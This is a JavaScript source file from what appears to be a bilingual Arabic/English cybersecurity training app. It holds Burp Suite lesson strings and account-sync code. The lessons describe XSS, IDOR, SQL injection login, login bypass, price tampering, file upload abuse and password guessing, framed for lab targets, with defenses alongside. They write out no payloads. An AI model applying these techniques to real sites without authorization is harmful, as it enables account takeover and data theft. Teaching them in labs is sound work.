تزرع كود جافاسكريبت يتنفذ في متصفح غيرك. جرّبها في حقل بحث أو تعليق اللاب.": "If the site displays your text in the page without sanitizing, you can plant JavaScript that runs in someone else's browser. Try it in the lab search or comment field.", "XSS علامة النجاح والدفاع": "XSS, success sign and defense", "النجاح: نافذة alert تظهر أو الكود يتنفذ. الدفاع: ترميز المخرجات حسب السياق وتنقية HTML وسياسة CSP.": "Success: an alert box appears or the code executes. Defense: context-aware output encoding, HTML sanitization and a CSP policy.", "IDOR الفكرة": "IDOR, the idea", "غيّر رقم المعرف في الطلب من Repeater. لو شفت بيانات مستخدم تاني من غير ما يطلب إذن، دي ثغرة IDOR: السيرفر وثق في الرقم وما تحققش من الملكية.": "Change the ID number in the request from Repeater. If you see another user's data without permission, that is IDOR: the server trusted the number and never checked ownership.", "IDOR علامة النجاح والدفاع": "IDOR, success sign and defense", "النجاح: بيانات أو فواتير أو رسائل مش بتاعتك تظهر. الدفاع: التحقق من ملكية كل مورد على السيرفر في كل طلب، مش إخفاء الرقم بس.": "Success: data, invoices or messages that are not yours appear. Defense: check ownership of every resource on the server on every request, not just hide the number.", "تجاوز تسجيل الدخول": "Login bypass tricks", "امسك طلب الدخول وجرّب: شيل باراميتر، غيّر قيمة true/false، أو عدّل رد السيرفر لو Intercept للردود شغال. كل ده على حسابات اللاب اللي انت عاملها.": "Catch the login request and try: removing a parameter, flipping a true/false value, or editing the server response with response interception on. All on lab accounts you created.", "تعديل السعر والكمية": "Price and quantity tampering", "في لاب متجر زي Juice Shop، امسك طلب الشراء وغيّر السعر أو الكمية لقيمة سالبة. لو السيرفر قبل، هو بيصدق أرقام العميل ودي ثغرة منطق أعمال.": "In a shop lab like Juice Shop, catch the checkout request and change the price or set a negative quantity. If the server accepts, it trusts client numbers — a business-logic flaw.", "رفع ملفات خطرة": "Dangerous file upload", "في لاب الرفع، جرّب ترفع ملف بامتداد مزدوج أو تغيّر نوع المحتوى في الطلب. الدفاع الصح: قائمة امتدادات مسموحة وفحص محتوى وتخزين بره مجلد التنفيذ.": "In the upload lab, try a double extension or changing the content type in the request. Proper defense: an extension allowlist, content checks, and storing files outside the executable folder.", "🧱 Extensions من BApp Store": "🧱 Extensions from the BApp Store", "الإضافات بتزود Burp إيه": "What extensions add", "إضافات جاهزة بتضيف أدوات جوه Burp: فحص، ترميز، تعاون. ثبّت من المتجر الرسمي جوه البرنامج بضغطة Install.": "Ready-made add-ons that bring extra tools into Burp: scanning, encoding, collaboration. Install from the official store inside the app with one Install click.", "Logger++ وTurbo Intruder": "Logger++ and Turbo Intruder", "Logger++ بيسجل الترافيك بفلاتر أقوى من التاريخ العادي. Turbo Intruder بيعمل هجمات سريعة بسكربتات، وده بيعوّض بطء Intruder المجاني جزئيًا.": "Logger++ logs traffic with stronger filters than normal history. Turbo Intruder runs fast scripted attacks, partly compensating for the free Intruder slowness.", "Autorize وParam Miner": "Autorize and Param Miner", "Autorize بيختبر صلاحيات الوصول تلقائيًا بحسابين. Param Miner بيكتشف باراميترز مخفية السيرفر بيستجيب لها ومش باينة في الصفحة.": "Autorize tests access control automatically with two accounts. Param Miner discovers hidden parameters the server responds to that are not visible in the page.", "قاعدة الإضافات": "The extensions rule", "ما تثبتش كل حاجة. ابدأ من غير إضافات لحد ما تفهم الأساس، وبعدين ضيف اللي بيحل مشكلة قابلتك فعلًا.": "Do not install everything. Start with no extensions until you understand the basics, then add what solves a problem you actually hit.", "🗺️ منهجية شغل كاملة": "🗺️ A complete working methodology", "الخطوة 1: حدّد النطاق": "Step 1: define the scope", "اكتب إيه اللاب أو الهدف المصرح بيه بالظبط وحطه في Scope. أي حاجة بره النطاق ما تلمسهاش حتى لو ظهرت في الترافيك.": "Write down exactly which lab or authorized target you are testing and put it in Scope. Anything outside scope stays untouched even if it appears in traffic.", "الخطوة 2: اتصفح وارسم الخريطة": "Step 2: browse and map", "امشِ في الموقع كله كمستخدم عادي وكمستخدم مسجل، وخلّي Site Map تتجمع. افهم الموقع بيشتغل إزاي قبل ما تهاجمه.": "Walk the whole site as a guest and as a logged-in user and let the Site Map build. Understand how the site works before attacking it.", "الخطوة 3: اجمع الباراميترز": "Step 3: collect parameters", "من التاريخ والخريطة اعمل قائمة: كل باراميتر وبياخد إيه وبيأثر في إيه. دي خريطة أهدافك للتجربة اليدوية.": "From history and the map, list every parameter, what it takes and what it affects. That is your target map for manual testing.", "الخطوة 4: جرّب يدويًا في Repeater": "Step 4: test manually in Repeater", "كل باراميتر جرّب عليه: علامة اقتباس، رقم مختلف، قيمة سالبة، نص طويل، حذف الباراميتر. تغيير واحد كل مرة وقارن الرد.": "For each parameter try: a quote, a different number, a negative value, long text, removing the parameter. One change at a time and compare responses.", "الخطوة 5: أتمت اللي يستاهل": "Step 5: automate what deserves it", "اللي محتاج محاولات كتير يروح Intruder بقائمة صغيرة مركزة. ما تأتمتش حاجة انت مش فاهمها يدويًا الأول.": "What needs many attempts goes to Intruder with a small focused list. Never automate something you do not understand manually first.", "الخطوة 6: وثّق ملحوظتك": "Step 6: document your finding", "اكتب: الثغرة فين، الطلب اللي أثبتها، الرد اللي ظهر، والأثر والدفاع. احفظ الطلب نفسه في المشروع عشان تقدر تعيد إثباتها.": "Write: where the flaw is, the request that proved it, the response you saw, the impact and the defense. Keep the request itself in the project so you can reproduce it.", "أخطاء المبتدئين": "Beginner mistakes", "نسيان Intercept شغال، الشغل بره النطاق، تغيير خمس حاجات مرة واحدة، وعدم حفظ المشروع. الأربعة دول بيضيعوا شغل أكتر من أي ثغرة.": "Forgetting Intercept is on, working out of scope, changing five things at once, and not saving the project. Those four waste more work than any vulnerability.", "المتصفح مش بيعدي على البروكسي": "Browser not going through the proxy", "اتأكد: Burp شغال، البروكسي على 127.0.0.1:8080، إعداد المتصفح أو FoxyProxy مفعّل، وIntercept مش واقف على طلب قديم. جرّب Burp Browser للفصل في المشكلة.": "Check: Burp is running, proxy on 127.0.0.1:8080, browser or FoxyProxy setting enabled, and Intercept not holding an old request. Try Burp Browser to isolate the problem.", "تحذير الشهادة والإنترنت وقف": "Certificate warning and dead internet", "تحذير الشهادة يعني شهادة CA مش متثبتة في المتصفح ده. والإنترنت واقف غالبًا لأن البروكسي مفعّل وBurp مقفول، اقفل FoxyProxy أو افتح Burp.": "A certificate warning means the CA cert is not installed in that browser. Dead internet usually means the proxy is on while Burp is closed; turn FoxyProxy off or open Burp.", "🏋️ تمارين تطبيقية متدرجة": "🏋️ Graded hands-on exercises", "تمرين 1: امسك وعدّل": "Exercise 1: catch and edit", "على DVWA: امسك طلب تسجيل دخول، غيّر اسم المستخدم في الطلب الممسوك، ومرّره. لاحظ رسالة الرد واكتبها في ملحوظة الخطوة.": "On DVWA: catch a login request, change the username in the held request, and forward it. Note the response message in the step note.", "تمرين 2: IDOR بإيدك": "Exercise 2: IDOR by hand", "اعمل حسابين في اللاب، وادخل بالأول وغيّر رقم id في طلب البروفايل لرقم التاني من Repeater. لو شفت بياناته، وثّق الطلب والرد.": "Create two lab accounts, log in as the first, and change the id in the profile request to the second account's from Repeater. If you see their data, document request and response.", "تمرين 3: SQL Injection دخول": "Exercise 3: SQL injection login", "في لاب الدخول جرّب حمولة الاقتباس المشهورة في حقل كلمة المرور من Repeater، وقارن الرد برد الدخول الفاشل العادي بـComparer.": "In the lab login, try the famous quote payload in the password field from Repeater, and compare the response with a normal failed login in Comparer.", "تمرين 4: XSS منعكسة ومخزنة": "Exercise 4: reflected and stored XSS", "جرّب حمولة alert في بحث اللاب، وبعدين في تعليق بيتحفظ. الفرق بين اللي بتظهر مرة واللي بتفضل لكل زائر هو قلب خطورة XSS.": "Try the alert payload in lab search, then in a saved comment. The difference between showing once and persisting for every visitor is the core of XSS severity.", "تمرين 5: Intruder صغير": "Exercise 5: small Intruder run", "على حساب لاب انت عامله، اعمل قائمة 10 كلمات مرور فيها الصح، وشغّل Sniper. حدّد الصف الناجح من طول الرد قبل ما تفتحه.": "On a lab account you created, make a 10-password list containing the right one and run Sniper. Spot the successful row by response length before opening it.", "تمرين 6: فك كوكي": "Exercise 6: decode a cookie", "دور في تاريخ اللاب على كوكي شكله Base64، فكّه في Decoder، عدّل قيمته، رمّزه تاني وحطه في الطلب من Repeater وشوف السيرفر هيصدقك ولا لأ.": "Find a Base64-looking cookie in the lab history, decode it in Decoder, edit its value, re-encode it and put it in the request from Repeater to see if the server believes you.", "تمرين 7: تقرير مصغر": "Exercise 7: mini report", "اختار ثغرة لقيتها في التمارين واكتبها كملحوظة كاملة: العنوان، الخطوات، الطلب، الرد، الأثر، الدفاع. دي أول لبنة في شغل التقارير الحقيقي.": "Pick a flaw you found in the exercises and write it as a full finding: title, steps, request, response, impact, defense. That is the first brick of real reporting work."});
  Object.assign(I18N_EN, L.EXTRA_I18N || {});
  Object.assign(I18N_EN, {
    'أشهر الهجمات اللي حصلت فعلًا، متقسمة حسب النوع: ويب وشبكات وكلمات مرور ونظام ومالوير وهندسة اجتماعية. كل هجوم فيه القصة والأوامر عشان تطبق التقنية على ماشين اللاب بتاعتك بس، والدفاع. الـIP اللي في الأوامر هو ماشين اللاب، عدّله لو ماشينك عنوانها مختلف. وكل هجوم عنده خريطة لاب: هتنفذها على إيه ولينك تنزيل رسمي أو Room جاهزة أو تقرير دراسة.':
    'The most famous real attacks, grouped by type: web, network, passwords, system, malware and social engineering. Each attack has the story, commands to reproduce the technique on your own lab machine only, and the defense. The IP in the commands is the lab machine; change it if yours differs. Every attack also has a lab map: what to run it on, plus an official download link, a ready-made room, or a study report.'
  });
  var _trKeys = null;
  var _trCache = Object.create(null);
  function trText(text) {
    if (currentLang() !== 'en') return text;
    var source = String(text);
    if (Object.prototype.hasOwnProperty.call(_trCache, source)) {
      return _trCache[source];
    }
    if (!_trKeys) _trKeys = Object.keys(I18N_EN).sort(function (a, b) {
      return b.length - a.length;
    });
    var out = source;
    _trKeys.forEach(function (k) {
      if (k && out.indexOf(k) !== -1) out = out.split(k).join(I18N_EN[k]);
    });
    if (Object.keys(_trCache).length < 4000) _trCache[source] = out;
    return out;
  }
  function currentLang() {
    return (state.settings && state.settings.lang === 'en') ? 'en' : 'ar';
  }
  function applyLanguage() {
    var lang = currentLang();
    document.documentElement.lang = lang === 'en' ? 'en' : 'ar';
    document.documentElement.dir = lang === 'en' ? 'ltr' : 'rtl';
  }
  /* Public contact links Ibrahim asked to show in the app. */
  function contactButtonsHtml(extraClass) {
    var en = currentLang() === 'en';
    var waText = en
      ? 'Hi Ibrahim, I am using CyberLab and I need help with:'
      : 'أهلًا إبراهيم، أنا بستخدم CyberLab ومحتاج مساعدة في:';
    var mailSubject = en ? 'CyberLab — I need help' : 'CyberLab — محتاج مساعدة';
    var mailBody = en
      ? 'Hi Ibrahim,\n\nI am using CyberLab and I need help with:\n'
      : 'أهلًا إبراهيم،\n\nأنا بستخدم CyberLab ومحتاج مساعدة في:\n';
    var waHref = 'https://wa.me/201080252981?text=' +
      encodeURIComponent(waText);
    var mailHref = 'mailto:ibrahimelsamahy55@gmail.com?subject=' +
      encodeURIComponent(mailSubject) + '&body=' +
      encodeURIComponent(mailBody);
    var waIcon = '<svg viewBox="0 0 24 24" aria-hidden="true" focusable="false">' +
      '<path d="M12 3.2a8.6 8.6 0 0 0-7.4 13L3.4 20.8l4.7-1.2A8.6 8.6 0 1 0 12 3.2Z" ' +
      'fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"/>' +
      '<path d="M8.7 7.5c.2-.5.6-.7 1-.5l.9.4c.4.2.6.6.5 1l-.3 1.1c-.1.3 0 .7.2 1 ' +
      'a7.2 7.2 0 0 0 2.9 2.9c.3.2.7.3 1 .2l1.1-.3c.4-.1.8.1 1 .5l.4.9c.2.4 0 .8-.5 1-2.8 1.2-7.9-2.6-8.6-6.2-.1-.7 0-1.4.4-2Z" ' +
      'fill="currentColor"/></svg>';
    var mailIcon = '<svg viewBox="0 0 24 24" aria-hidden="true" focusable="false">' +
      '<rect x="3" y="5.5" width="18" height="13" rx="2.5" fill="none" ' +
      'stroke="currentColor" stroke-width="1.8"/>' +
      '<path d="m4.5 7.5 7.5 5.6 7.5-5.6" fill="none" stroke="currentColor" ' +
      'stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"/></svg>';
    return '<div class="contact-actions ' + (extraClass || '') + '">' +
      '<a class="contact-btn contact-whatsapp" href="' + waHref +
        '" target="_blank" rel="noopener noreferrer" ' +
        'aria-label="محتاج مساعدة؟ كلمني واتساب">' +
        '<span class="contact-icon">' + waIcon + '</span>' +
        '<span>محتاج مساعدة؟ كلمني واتساب</span></a>' +
      '<a class="contact-btn contact-email" href="' + mailHref +
        '" target="_blank" rel="noopener noreferrer" aria-label="ابعتلي إيميل">' +
        '<span class="contact-icon">' + mailIcon + '</span>' +
        '<span>ابعتلي إيميل</span></a></div>';
  }

  Object.assign(I18N_EN, {
    'الماشينز وخطواتك محفوظة محليًا، وملاحظات الخزنة مشفرة. النسخة الاحتياطية فيها التقدم بس، من غير الخزنة أو الأسرار.':
      'Machines and steps are stored locally, and vault notes are encrypted. The backup contains progress only, with no vault or secrets.',
    'تصدير نسخة تقدم JSON': 'Export progress JSON',
    'استيراد ودمج نسخة تقدم': 'Import and merge progress'
  });
  /* ---------- accounts + progress sync (v2.15.1) ----------
     Optional Supabase Auth account. Guests keep everything locally.
     Only learning progress syncs; VaultX, passwords, secrets and the
     laptop-link token never leave the device. */
  function accountConfigured() {
    return /^https:\/\/[^/]+$/.test(SUPABASE_URL) && !!SUPABASE_ANON_KEY;
  }
  function secureBridge() {
    var b = window.AndroidBridge;
    return (b && b.secureSetSession && b.secureSessionUser &&
      b.secureRefresh && b.secureClearSession) ? b : null;
  }
  function parseStoredSession(raw) {
    try {
      var data = JSON.parse(raw || 'null');
      if (data && data.refreshToken && data.user && data.user.id &&
          data.user.email) {
        return { accessToken: data.accessToken || '',
          refreshToken: data.refreshToken,
          expiresAt: Number(data.expiresAt) || 0,
          user: { id: String(data.user.id),
            email: String(data.user.email).slice(0, 254) } };
      }
    } catch (e) { /* guest */ }
    return null;
  }
  function loadAuthSession() {
    var bridge = secureBridge();
    var legacy = null;
    try {
      legacy = parseStoredSession(localStorage.getItem(AUTH_KEY)) ||
        parseStoredSession(sessionStorage.getItem(AUTH_KEY));
    } catch (e) { /* guest */ }
    if (bridge) {
      try {
        var user = JSON.parse(bridge.secureSessionUser() || 'null');
        if (user && user.id && user.email) {
          localStorage.removeItem(AUTH_KEY);
          sessionStorage.removeItem(AUTH_KEY);
          return { accessToken: '', refreshToken: '', expiresAt: 0,
            user: { id: String(user.id),
              email: String(user.email).slice(0, 254) } };
        }
        if (legacy) {
          /* One-time migration: refresh token moves into Android
             Keystore-backed storage and plaintext copies are deleted. */
          bridge.secureSetSession(legacy.refreshToken,
            JSON.stringify(legacy.user));
          localStorage.removeItem(AUTH_KEY);
          sessionStorage.removeItem(AUTH_KEY);
          return { accessToken: legacy.accessToken, refreshToken: '',
            expiresAt: legacy.expiresAt, user: legacy.user };
        }
      } catch (e) { /* fall through to browser storage */ }
    }
    return legacy;
  }
  var authSession = loadAuthSession();
  var authMeta = { lastSyncAt: '', pendingSync: false, localUpdatedAt: '' };
  try {
    var savedMeta = JSON.parse(localStorage.getItem(AUTH_KEY + '.meta') || 'null');
    if (savedMeta) authMeta = Object.assign(authMeta, savedMeta);
  } catch (e) { /* fresh meta */ }
  var accountBusy = false;
  var accountMessage = '';
  var accountEmailDraft = '';
  var resendCooldownUntil = 0;
  var resendCooldownTimer = null;
  var syncTimer = null;
  var authGeneration = 0;
  function persistAuth() {
    try {
      var bridge = secureBridge();
      if (bridge) {
        localStorage.removeItem(AUTH_KEY);
        sessionStorage.removeItem(AUTH_KEY);
        if (!authSession) bridge.secureClearSession();
        else if (authSession.refreshToken) {
          bridge.secureSetSession(authSession.refreshToken,
            JSON.stringify(authSession.user));
          authSession.refreshToken = '';
        }
      } else if (authSession) {
        /* Browser fallback: tab-session storage only, never persistent
           localStorage. Access token remains short-lived. */
        sessionStorage.setItem(AUTH_KEY, JSON.stringify(authSession));
        localStorage.removeItem(AUTH_KEY);
      } else {
        sessionStorage.removeItem(AUTH_KEY);
        localStorage.removeItem(AUTH_KEY);
      }
      localStorage.setItem(AUTH_KEY + '.meta', JSON.stringify(authMeta));
    } catch (e) { /* storage full: account still works this session */ }
  }
  function acct(en, ar) { return currentLang() === 'en' ? en : ar; }
  function syncStatusText() {
    if (!accountConfigured()) return acct('Accounts are being prepared',
      'الحسابات لسه بتتجهز');
    if (!authSession) return acct('Guest mode — progress stays on this device',
      'وضع الضيف — تقدمك محفوظ على الجهاز ده');
    if (accountBusy) return acct('Syncing…', 'بيزامن…');
    if (authMeta.pendingSync) return acct('Changes waiting to sync',
      'في تغييرات مستنية المزامنة');
    if (authMeta.lastSyncAt) {
      return acct('Last synced: ', 'آخر مزامنة: ') +
        new Date(authMeta.lastSyncAt).toLocaleString(
          currentLang() === 'en' ? 'en-GB' : 'ar-EG');
    }
    return acct('Signed in — not synced yet', 'مسجل دخول — لسه ما اتزامنش');
  }
  function drawerAccountHtml() {
    var name = publicProfile
      ? (publicProfile.display_name || publicProfile.username) +
        ' · @' + publicProfile.username + ' · ' +
        acct('Level ', 'مستوى ') + (Number(publicProfile.level) || 1)
      : authSession ? authSession.user.email
      : acct('Guest', 'ضيف');
    return '<button type="button" class="drawer-account" ' +
      'data-action="account-open" aria-label="' +
      esc(acct('Account and progress sync', 'الحساب ومزامنة التقدم')) + '">' +
      (publicProfile ? avatarHtml(publicProfile, 'drawer-profile-avatar')
        : '<span class="drawer-account-icon" aria-hidden="true">👤</span>') +
      '<span class="drawer-account-text"><strong>' + esc(name) + '</strong>' +
      '<span>' + esc(syncStatusText()) + '</span></span></button>';
  }
  function backupButtonsHtml() {
    return '<div class="account-actions">' +
      '<button type="button" class="btn" data-action="export">' +
        acct('Export local backup', 'تصدير نسخة احتياطية محلية') + '</button>' +
      '<button type="button" class="btn" data-action="import">' +
        acct('Import backup', 'استيراد نسخة احتياطية') + '</button></div>' +
      '<p class="muted account-note">' + acct(
        'The backup contains progress, notes, machine order and settings only. VaultX and secrets are never included.',
        'النسخة فيها التقدم والملاحظات وترتيب الماشينز والإعدادات بس. الخزنة والأسرار مش جواها أبدًا.') +
      '</p>';
  }
  function accountCardHtml() {
    var html = '<div class="card glass account-card" id="accountCard">' +
      '<h3>👤 ' + acct('Your account & progress', 'حسابك وتقدمك') + '</h3>';
    if (accountMessage) {
      html += '<p class="account-message" role="status">' +
        esc(accountMessage) + '</p>';
    }
    if (!accountConfigured()) {
      html += '<p><strong>' + acct('Guest', 'ضيف') + '</strong></p>' +
        '<p class="muted">' + acct(
          'Accounts are being prepared. Sign-in will open once the CyberLab Supabase project is connected; until then everything works locally as a guest and the local backup below works right now.',
          'الحسابات لسه بتتجهز. تسجيل الدخول هيفتح أول ما مشروع Supabase بتاع CyberLab يتوصل؛ لحد وقتها كل حاجة شغالة محليًا كضيف، والنسخ الاحتياطي اللي تحت شغال دلوقتي.') +
        '</p>' + backupButtonsHtml() + '</div>';
      return html;
    }
    if (!authSession) {
      html += '<p class="muted">' + acct(
          'Optional: create an account so your progress follows you to any phone. Guests can use everything locally.',
          'اختياري: اعمل حساب عشان تقدمك يمشي معاك على أي فون. الضيف يقدر يستخدم كل حاجة محليًا.') +
        '</p>' +
        '<div class="field"><label for="accountEmail">' +
          acct('Email', 'الإيميل') + '</label>' +
          '<input id="accountEmail" type="email" autocomplete="email" dir="ltr" value="' +
          esc(accountEmailDraft) + '"></div>' +
        '<div class="field"><label for="accountPassword">' +
          acct('Password (8+ characters)', 'الباسورد (8 حروف على الأقل)') +
          '</label><input id="accountPassword" type="password" ' +
          'autocomplete="current-password" dir="ltr"></div>' +
        '<div class="account-actions">' +
          '<button type="button" class="btn btn-primary" data-action="account-login"' +
            (accountBusy ? ' disabled' : '') + '>' +
            acct('Sign in', 'تسجيل دخول') + '</button>' +
          '<button type="button" class="btn" data-action="account-signup"' +
            (accountBusy ? ' disabled' : '') + '>' +
            acct('Create account', 'إنشاء حساب') + '</button>' +
          '<button type="button" class="btn" data-action="account-reset"' +
            (accountBusy ? ' disabled' : '') + '>' +
            acct('Forgot password', 'نسيت الباسورد') + '</button>' +
          '<button type="button" class="btn" data-action="account-resend"' +
            ((accountBusy || Date.now() < resendCooldownUntil)
              ? ' disabled' : '') + '>' +
            acct('Resend confirmation email',
              'إعادة إرسال إيميل التأكيد') + '</button></div>' +
        backupButtonsHtml() + '</div>';
      return html;
    }
    html += '<p><strong dir="ltr">' + esc(authSession.user.email) +
      '</strong></p><p class="muted">' + esc(syncStatusText()) + '</p>' +
      '<div class="account-actions">' +
        '<button type="button" class="btn btn-primary" data-action="account-sync"' +
          (accountBusy ? ' disabled' : '') + '>' +
          acct('Sync now', 'مزامنة دلوقتي') + '</button>' +
        '<button type="button" class="btn" data-action="account-logout"' +
          (accountBusy ? ' disabled' : '') + '>' +
          acct('Sign out', 'تسجيل خروج') + '</button>' +
        '<button type="button" class="btn" data-action="nav" data-view="profile">' +
          acct('My profile', 'بروفايلي') + '</button>' +
        '<button type="button" class="btn" data-action="nav" data-view="leaderboard">' +
          acct('Leaderboard', 'الليدربورد') + '</button></div>' +
      backupButtonsHtml() + '</div>';
    return html;
  }
  function refreshAccountUi() {
    renderNav();
    if (ui.view === 'settings' || ui.view === 'profile' ||
        ui.view === 'leaderboard' || ui.view === 'dashboard') {
      renderView();
      translateActive();
    }
  }
  function supabaseRequest(path, options) {
    options = options || {};
    var headers = { apikey: SUPABASE_ANON_KEY,
      'Content-Type': 'application/json' };
    /* Publishable keys go in apikey only; Bearer is reserved for the
       signed-in user's session token. */
    if (options.token) {
      headers.Authorization = 'Bearer ' + options.token;
    }
    if (options.prefer) headers.Prefer = options.prefer;
    return fetch(SUPABASE_URL + path, {
      method: options.method || 'GET', headers: headers,
      body: options.body ? JSON.stringify(options.body) : undefined
    }).then(function (res) {
      return res.text().then(function (text) {
        var data = null;
        try { data = text ? JSON.parse(text) : null; } catch (e) { /* text */ }
        if (!res.ok) {
          var msg = (data && (data.msg || data.message ||
            data.error_description || data.error)) || ('HTTP ' + res.status);
          var err = new Error(msg);
          err.status = res.status;
          err.code = data && data.code;
          err.details = data && (data.details || data.hint);
          throw err;
        }
        return data;
      });
    });
  }
  function setAuthSession(data) {
    if (!data || !data.access_token || !data.user) return false;
    authSession = { accessToken: data.access_token,
      refreshToken: data.refresh_token || '',
      expiresAt: Date.now() + ((Number(data.expires_in) || 3600) * 1000),
      user: { id: data.user.id, email: data.user.email || '' } };
    persistAuth();
    return true;
  }
  function ensureFreshSession() {
    if (!authSession) return Promise.reject(new Error('guest'));
    if (authSession.accessToken &&
        authSession.expiresAt - Date.now() > 60000) {
      return Promise.resolve(authSession);
    }
    var bridge = secureBridge();
    if (bridge) {
      return new Promise(function (resolve, reject) {
        window.__clSecureRefresh = function (json) {
          try {
            var data = JSON.parse(json || 'null');
            if (!data || !data.access_token || !setAuthSession(data)) {
              throw new Error('session');
            }
            resolve(authSession);
          } catch (e) { reject(new Error('session')); }
        };
        bridge.secureRefresh();
      });
    }
    return supabaseRequest('/auth/v1/token?grant_type=refresh_token', {
      method: 'POST', body: { refresh_token: authSession.refreshToken }
    }).then(function (data) {
      if (!setAuthSession(data)) throw new Error('session');
      return authSession;
    }).catch(function (err) {
      if (err && (err.status === 400 || err.status === 401)) {
        clearLocalAuthState();
        accountMessage = acct('Your session expired. Sign in again.',
          'جلستك انتهت. سجل دخول تاني.');
        refreshAccountUi();
      }
      throw err;
    });
  }
  function accountInputs() {
    var email = ($('accountEmail') || {}).value || '';
    var password = ($('accountPassword') || {}).value || '';
    return { email: email.trim(), password: password };
  }
  function validAccountInputs(input, needPassword) {
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(input.email)) {
      accountMessage = acct('Enter a valid email address.',
        'اكتب إيميل صحيح.');
      return false;
    }
    if (needPassword && input.password.length < 8) {
      accountMessage = acct('Password must be at least 8 characters.',
        'الباسورد لازم 8 حروف على الأقل.');
      return false;
    }
    return true;
  }
  function accountAuthAction(kind) {
    if (!accountConfigured() || accountBusy) return;
    var input = accountInputs();
    accountEmailDraft = input.email;
    if (!validAccountInputs(input,
        kind !== 'reset' && kind !== 'resend')) {
      refreshAccountUi(); return;
    }
    if (kind === 'resend' && Date.now() < resendCooldownUntil) {
      accountMessage = acct(
        'Please wait about a minute before asking for another confirmation email, and check Spam/Junk too.',
        'استنى حوالي دقيقة قبل ما تطلب إيميل تأكيد تاني، وبص في Spam/Junk كمان.');
      refreshAccountUi(); return;
    }
    if ($('accountPassword')) $('accountPassword').value = '';
    accountBusy = true;
    accountMessage = kind === 'resend'
      ? acct('Sending the confirmation email…', 'بنبعت إيميل التأكيد…')
      : '';
    refreshAccountUi();
    var request;
    if (kind === 'signup') {
      request = supabaseRequest('/auth/v1/signup', { method: 'POST',
        body: { email: input.email, password: input.password } });
    } else if (kind === 'login') {
      request = supabaseRequest('/auth/v1/token?grant_type=password', {
        method: 'POST',
        body: { email: input.email, password: input.password } });
    } else if (kind === 'resend') {
      request = supabaseRequest('/auth/v1/resend', { method: 'POST',
        body: { type: 'signup', email: input.email } });
    } else {
      request = supabaseRequest('/auth/v1/recover', { method: 'POST',
        body: { email: input.email } });
    }
    request.then(function (data) {
      accountBusy = false;
      if (kind === 'resend') {
        resendCooldownUntil = Date.now() + 60000;
        clearTimeout(resendCooldownTimer);
        resendCooldownTimer = setTimeout(refreshAccountUi, 60500);
        accountMessage = acct(
          'Confirmation email requested. Check your inbox and Spam/Junk, then sign in after confirming.',
          'طلبنا إيميل التأكيد. بص في الإنبوكس وSpam/Junk، وبعد التأكيد سجل دخول.');
        refreshAccountUi(); return;
      }
      if (kind === 'reset') {
        accountMessage = acct(
          'If this email has an account, a password-reset link is on its way.',
          'لو الإيميل ده له حساب، لينك استرجاع الباسورد في الطريق.');
        refreshAccountUi(); return;
      }
      if (setAuthSession(data)) {
        accountMessage = acct('Signed in. Syncing your progress…',
          'تم تسجيل الدخول. بنزامن تقدمك…');
        refreshAccountUi();
        syncNow(false);
      } else {
        accountMessage = acct(
          'Account created. Confirm your email, then sign in.',
          'الحساب اتعمل. أكّد إيميلك وبعدين سجل دخول.');
        refreshAccountUi();
      }
    }).catch(function (err) {
      accountBusy = false;
      if (kind === 'resend' && (err.status === 429 ||
          /rate|too many|wait|seconds/i.test(err.message || ''))) {
        resendCooldownUntil = Date.now() + 60000;
        clearTimeout(resendCooldownTimer);
        resendCooldownTimer = setTimeout(refreshAccountUi, 60500);
        accountMessage = acct(
          'Too many requests. Wait about a minute, check Spam/Junk, then try again.',
          'طلبات كتير ورا بعض. استنى حوالي دقيقة، بص في Spam/Junk، وبعدين جرّب تاني.');
      } else {
        accountMessage = acct('Account error: ', 'حصلت مشكلة في الحساب: ') +
          err.message;
      }
      refreshAccountUi();
    });
  }
  function clearLocalAuthState() {
    authGeneration += 1;
    authSession = null;
    publicProfile = null; profileLoadedFor = '';
    profileMessage = ''; profileSetupNeeded = false;
    profileDraft = { username: '', displayName: '', bio: '',
      avatarEmoji: '🥷', avatarColor: '#22c55e' };
    accountEmailDraft = '';
    leaderboardState.rows = null; leaderboardState.loaded = false;
    leaderboardState.error = ''; leaderboardState.setupNeeded = false;
    authMeta.pendingSync = false; authMeta.lastSyncAt = '';
    authMeta.localUpdatedAt = '';
    clearTimeout(syncTimer); clearTimeout(profileStatsTimer);
    if (typeof lockVault === 'function') lockVault(true);
    persistPublicProfile(); persistAuth();
  }
  function accountLogout() {
    if (!authSession || accountBusy) return;
    accountBusy = true; refreshAccountUi();
    var token = authSession.accessToken;
    var finish = function () {
      accountBusy = false;
      clearLocalAuthState();
      accountMessage = acct('Signed out. Guest progress stays on this device.',
        'تم تسجيل الخروج. تقدم الضيف لسه على الجهاز ده.');
      refreshAccountUi();
    };
    /* Refresh first when possible so server-side revocation uses a
       valid access token; local sign-out happens either way. */
    ensureFreshSession().then(function (session) {
      return supabaseRequest('/auth/v1/logout',
        { method: 'POST', token: session.accessToken });
    }).catch(function () {
      if (!token) return null;
      return supabaseRequest('/auth/v1/logout',
        { method: 'POST', token: token }).catch(function () { return null; });
    }).then(finish, finish);
  }
  function applyProgress(progress) {
    var keepVault = state.vault;
    var keepLink = state.settings.link;
    var raw = { profile: progress.profile,
      settings: Object.assign({}, progress.settings, { link: keepLink }),
      machines: progress.machines, vault: keepVault };
    state = normalizeState(raw);
    suppressSyncSchedule = true;
    save();
    suppressSyncSchedule = false;
    applyScene();
  }
  function scheduleSync() {
    authMeta.localUpdatedAt = new Date().toISOString();
    if (!accountConfigured() || !authSession) { persistAuth(); return; }
    authMeta.pendingSync = true; persistAuth();
    scheduleProfileStats();
    clearTimeout(syncTimer);
    syncTimer = setTimeout(function () { syncNow(true); }, 2500);
  }
  function syncNow(silent) {
    if (!accountConfigured() || !authSession || accountBusy) return;
    if (navigator.onLine === false) {
      authMeta.pendingSync = true; persistAuth();
      if (!silent) {
        accountMessage = acct('You are offline; changes will sync later.',
          'إنت أوفلاين؛ التغييرات هتتزامن بعدين.');
      }
      refreshAccountUi(); return;
    }
    accountBusy = true; refreshAccountUi();
    ensureFreshSession().then(function (session) {
      var path = '/rest/v1/user_progress?select=data,updated_at&user_id=eq.' +
        encodeURIComponent(session.user.id);
      return supabaseRequest(path, { token: session.accessToken })
        .then(function (rows) {
          var remote = null;
          if (rows && rows[0] && rows[0].data) {
            remote = L.normalizeProgressData(rows[0].data);
            if (remote && rows[0].updated_at) {
              remote.updated_at = rows[0].updated_at;
            }
          }
          var local = L.buildProgressData(state,
            authMeta.localUpdatedAt || new Date().toISOString());
